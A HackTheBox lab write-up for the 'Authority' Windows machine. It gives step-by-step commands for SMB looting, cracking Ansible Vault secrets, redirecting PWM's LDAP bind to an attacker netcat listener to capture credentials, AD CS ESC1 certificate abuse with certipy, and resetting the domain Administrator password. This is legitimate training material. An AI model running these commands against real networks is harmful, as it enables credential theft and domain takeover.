---
description: >-
  HackTheBox Authority Medium Windows writeup covering SMB enumeration, Ansible
  Vault recovery, PWM LDAP credential disclosure, WinRM access, and AD CS ESC1
  certificate abuse.
icon: microsoft
---

# Authority HackTheBox Writeup: Ansible Vault, PWM and AD CS ESC1

{% embed url="https://app.hackthebox.com/machines/Authority" %}

{% hint style="warning" %}
**Skills:**

* Active Directory and SMB enumeration
* Ansible Vault password recovery and secret decryption
* PWM LDAP credential disclosure
* Active Directory Certificate Services ESC1 abuse
{% endhint %}

### Reconnaissance

Create a workspace and confirm that the target is reachable:

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.229.56
```

<figure><img src="../../.gitbook/assets/image (3386).png" alt=""><figcaption></figcaption></figure>

Run a full TCP scan:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.229.56  -oG allPorts
```

The scan identifies the following open ports:

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,8443,9389,47001,49664,49665,49666,49667,49671,49680,49681,49684,49687,49690,49698,59138,59146

<figure><img src="../../.gitbook/assets/image (3387).png" alt=""><figcaption></figcaption></figure>

Enumerate service versions:

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,8443,9389,47001,49664,49665,49666,49667,49671,49680,49681,49684,49687,49690,49698,59138,59146 10.129.229.56 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3374).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3375).png" alt=""><figcaption></figcaption></figure>

Add the discovered domain names to `/etc/hosts`:

```bash
echo '10.129.229.56 authority.htb.corp htb.corp ' >> /etc/hosts
```

### SMB discovery and Ansible Vault recovery

Enumerate SMB as the `guest` user:

```bash
smbmap -H "10.129.229.56" -u 'guest' -p ''
```

The `Development` share is readable.

<figure><img src="../../.gitbook/assets/image (3376).png" alt=""><figcaption></figcaption></figure>

Connect to the share:

```bash
smbclient --user 'guest' "//10.129.229.56/Development"
```

The share contains four directories:

ADCS\
LDAP\
PWM\
SHARE

Download the available files:

```bash
recurse ON
prompt OFF
mget *
```

<figure><img src="../../.gitbook/assets/image (3378).png" alt=""><figcaption></figcaption></figure>

Search the downloaded files for passwords:

```bash
grep -rIn -- 'pass' .
```

The ADCS configuration contains passphrases:

```bash
./main.yml:12:ca_passphrase: SuP3rS3creT
./main.yml:29:#     passphrase: S3creT
```

<figure><img src="../../.gitbook/assets/image (3379).png" alt=""><figcaption></figcaption></figure>

The PWM files also contain Tomcat credentials:

```bash
./ansible_inventory:2:ansible_password: Welcome1
./templates/tomcat-users.xml.j2:7:<user username="admin" password="T0mc@tAdm1n" roles="manager-gui"/>  
./templates/tomcat-users.xml.j2:8:<user username="robot" password="T0mc@tR00t" roles="manager-script"/>
```

<figure><img src="../../.gitbook/assets/image (3380).png" alt=""><figcaption></figcaption></figure>

The PWM default configuration includes three Ansible Vault values:

```bash
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp
pwm_http_port: "{{ http_port }}"
pwm_https_port: "{{ https_port }}"
pwm_https_enable: true

pwm_require_ssl: false

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          6134353663663462373265633832356663356239383039640a346431373431666433343434366139
          35653634376333666234613466396534343030656165396464323564373334616262613439343033
          6334326263326364380a653034313733326639323433626130343834663538326439636232306531
          3438

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          3335616263326464633832376261306131303337653964350a363663623132353136346631396662
          38656432323830393339336231373637303535613636646561653637386634613862316638353530
          3930356637306461350a316466663037303037653761323565343338653934646533663365363035
          6531

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          3437333035366235613437373733316635313530326639330a643034623530623439616136363563
          34646237336164356438383034623462323531316333623135383134656263663266653938333334
          3238343230333633350a646664396565633037333431626163306531336336326665316430613566
          3764
```

Save each vault value to a separate file. Convert them to John the Ripper format:

```bash
ansible2john.py hash1.txt > hash1

ansible2john.py hash22.txt > hash

ansible2john.py hash3.txt > hash3
```

<figure><img src="../../.gitbook/assets/image (3382).png" alt=""><figcaption></figcaption></figure>

Crack the hashes with the RockYou wordlist:

```bash
john --wordlist=`fzf-wordlists` hash1
john --wordlist=`fzf-wordlists` hash2
john --wordlist=`fzf-wordlists` hash3
```

All three vault values use the same password:

* `!@#$%^&*`

<figure><img src="../../.gitbook/assets/image (3383).png" alt=""><figcaption></figcaption></figure>

Decrypt each Ansible Vault value:

```bash
cat hash1.txt | ansible-vault decrypt
```

* `svc_pwm`

```bash
cat hash2.txt | ansible-vault decrypt
```

* `pWm_@dm!N_!23`

```bash
cat hash3.txt | ansible-vault decrypt
```

* `DevT3st@123`

### PWM LDAP credential disclosure

Use `DevT3st@123` to access the PWM Configuration Manager on port `8443`.

<figure><img src="../../.gitbook/assets/image (3385).png" alt=""><figcaption></figcaption></figure>

Then access the Configuration Editor with `pWm_@dm!N_!23`.

<figure><img src="../../.gitbook/assets/image (3388).png" alt=""><figcaption></figcaption></figure>

Add a new LDAP server that points to the attacker-controlled host. Start a listener on port `389`:

```bash
nc -nvlp 389
```

Use the following LDAP endpoint in the PWM configuration:

```bash
ldap://10.10.14.40:389
```

<figure><img src="../../.gitbook/assets/image (3389).png" alt=""><figcaption></figcaption></figure>

PWM sends the LDAP bind credentials to the listener:

{% code overflow="wrap" %}
```bash
0Y`T;CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb�lDaP_1n_th3_cle4r!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3391).png" alt=""><figcaption></figcaption></figure>

The recovered credentials are:

* Username: `svc_ldap`
* Password: `lDaP_1n_th3_cle4r!`

Validate the credentials and enumerate SMB shares:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
nxc smb 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' --shares
```
{% endcode %}

The account can access the `Department Shares` directory.

<figure><img src="../../.gitbook/assets/image (3392).png" alt=""><figcaption></figcaption></figure>

The directory contains no useful files.

<figure><img src="../../.gitbook/assets/image (3393).png" alt=""><figcaption></figcaption></figure>

The same account has WinRM access. Connect and retrieve the user flag:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'    
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1).png" alt=""><figcaption></figcaption></figure>

### AD CS ESC1 privilege escalation

Enumerate Active Directory Certificate Services:

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -M adcs
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3394).png" alt=""><figcaption></figcaption></figure>

Check for vulnerable certificate templates:

{% code overflow="wrap" %}
```bash
certipy find -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -vulnerable -stdout
```
{% endcode %}

The `CorpVPN` template is vulnerable to ESC1. The certification authority is `AUTHORITY-CA`.

<figure><img src="../../.gitbook/assets/image (3395).png" alt=""><figcaption></figcaption></figure>

Request a certificate for `Administrator`:

{% code overflow="wrap" %}
```bash
certipy req -u svc_ldap@authority.htb -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -ca AUTHORITY-CA -template CorpVPN -upn administrator
```
{% endcode %}

The request fails with `CERTSRV_E_TEMPLATE_DENIED`.

<figure><img src="../../.gitbook/assets/image (1) (1).png" alt=""><figcaption></figcaption></figure>

`svc_ldap` can create up to ten computer accounts. Confirm the machine-account quota, then create a computer account:

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -M maq

addcomputer.py -computer-name 'jordan' -computer-pass 'Password1234!' -dc-host authority.htb -domain-netbios "authority.htb" "authority.htb"/"svc_ldap":'lDaP_1n_th3_cle4r!'

# Or:

bloodyad --host authority.htb -d authority.htb -u svc_ldap -p 'lDaP_1n_th3_cle4r!' add computer jordan Password1234!
```
{% endcode %}

This creates the `jordan$` machine account.

<figure><img src="../../.gitbook/assets/image (2).png" alt=""><figcaption></figcaption></figure>

Request an Administrator certificate through the vulnerable template:

{% code overflow="wrap" %}
```bash
certipy req -u jordan$ -p 'Password1234!' -target-ip 10.129.229.56 -dc-ip 10.129.229.56 -ca AUTHORITY-CA -template CorpVPN -upn administrator@authority.htb -sid S-1-5-21-622327497-3269355298-2248959698-500
```
{% endcode %}

The request creates `administrator.pfx`.

<figure><img src="../../.gitbook/assets/image (3).png" alt=""><figcaption></figcaption></figure>

Kerberos authentication fails with `KDC_ERR_PADATA_TYPE_NOSUPP`. Extract the certificate and private key for Pass-the-Certificate:

{% code overflow="wrap" %}
```bash
certipy cert -pfx administrator.pfx -nokey -out user.crt 

certipy cert -pfx administrator.pfx -nocert -out user.key
```
{% endcode %}

Grant the `Administrator` account the rights required for certificate-based modification:

{% code overflow="wrap" %}
```bash
passthecert.py -action modify_user -crt "user.crt" -key "user.key" -domain "authority.htb" -dc-ip "10.129.229.56" -target "administrator" -elevate
```
{% endcode %}

Open an LDAP shell with the certificate:

{% code overflow="wrap" %}
```bash
passthecert.py -action ldap-shell -crt user.crt -key user.key -domain "authority.htb" -dc-ip "10.129.229.56" 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3396).png" alt=""><figcaption></figcaption></figure>

Authenticate to LDAP with the Administrator certificate:

{% code overflow="wrap" %}
```bash
certipy auth -pfx administrator.pfx -dc-ip "10.129.229.56" -ldap-shell
```
{% endcode %}

Reset the `Administrator` password:

{% code overflow="wrap" %}
```bash
change_password Administrator Password1234!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3397).png" alt=""><figcaption></figcaption></figure>

Connect as `Administrator` and retrieve the root flag:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.229.56 -u 'Administrator' -p Password1234!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3398).png" alt=""><figcaption></figcaption></figure>
